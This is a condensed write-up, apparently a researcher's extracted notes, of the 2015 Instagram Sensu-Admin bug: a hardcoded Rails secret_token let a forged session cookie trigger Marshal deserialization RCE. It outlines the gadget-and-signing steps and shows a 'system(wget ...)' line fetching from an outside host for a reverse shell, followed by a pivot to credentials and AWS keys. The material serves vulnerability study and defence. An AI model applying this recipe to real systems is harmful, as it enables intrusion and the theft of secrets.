# Extracted: Instagram's Million Dollar Bug (Ruby/Rails Marshal RCE)
Source: 13-instagram-million-dollar-bug-ruby-rce.md | http://exfiltrated.com/research-Instagram-RCE.php (2015)

- Vuln type / sub-variant: Ruby on Rails session-cookie Marshal deserialization RCE via a LEAKED signing key.
- Target type: sensu.instagram.com (open-source Sensu-Admin Rails app).
- Recon signal: app is a known open-source Rails project -> check its repo for a hardcoded `secret_token`/`secret_key_base` left unchanged in prod.
- Root cause: `config/initializers/secret_token.rb` had a HARDCODED Ruby secret_token (in the public sensu/sensu-admin repo); Instagram kept it. Rails <=3.x signs-then-Marshal.load's session cookies -> known key = forge a valid signed cookie -> Marshal.load RCE (CVE-2013-3221 class).
- Exploitation steps: build a Rails 3.2.10 Marshal gadget (ERB/DeprecatedInstanceVariableProxy chain eval'ing Ruby) locally, confirm `Marshal.load` runs it; sign with the leaked secret_token; put base64-object `--` HMAC into `_sensu-admin_session` cookie; send -> server verifies signature, deserializes -> `system("wget http://exfiltrated.com/...")` -> reverse shell.
- Bypasses: the HMAC signature is satisfied because the key leaked.
- Impact: RCE -> config.json -> Postgres creds (weak bcrypt passwords: "changeme" x6) + AWS key -> S3 key-chaining -> ALL Instagram secret key material (source, SSL private keys, signing keys, API keys). Whole-company compromise from one server.
- Bounty: disputed (Facebook refused, drama).
- Lesson: a LEAKED SIGNING KEY makes a signed-serialized cookie trivial RCE - the HMAC only proves provenance, not safety. Always check if the framework secret (Rails secret_token/secret_key_base, ASP.NET machineKey, Django SECRET_KEY) is hardcoded in an open-source base or public repo. Rails signed cookies pre-5.0 used Marshal (RCE); 4.1+ moved to JSON. Defense-in-depth failure: one RCE cascaded to full key compromise.
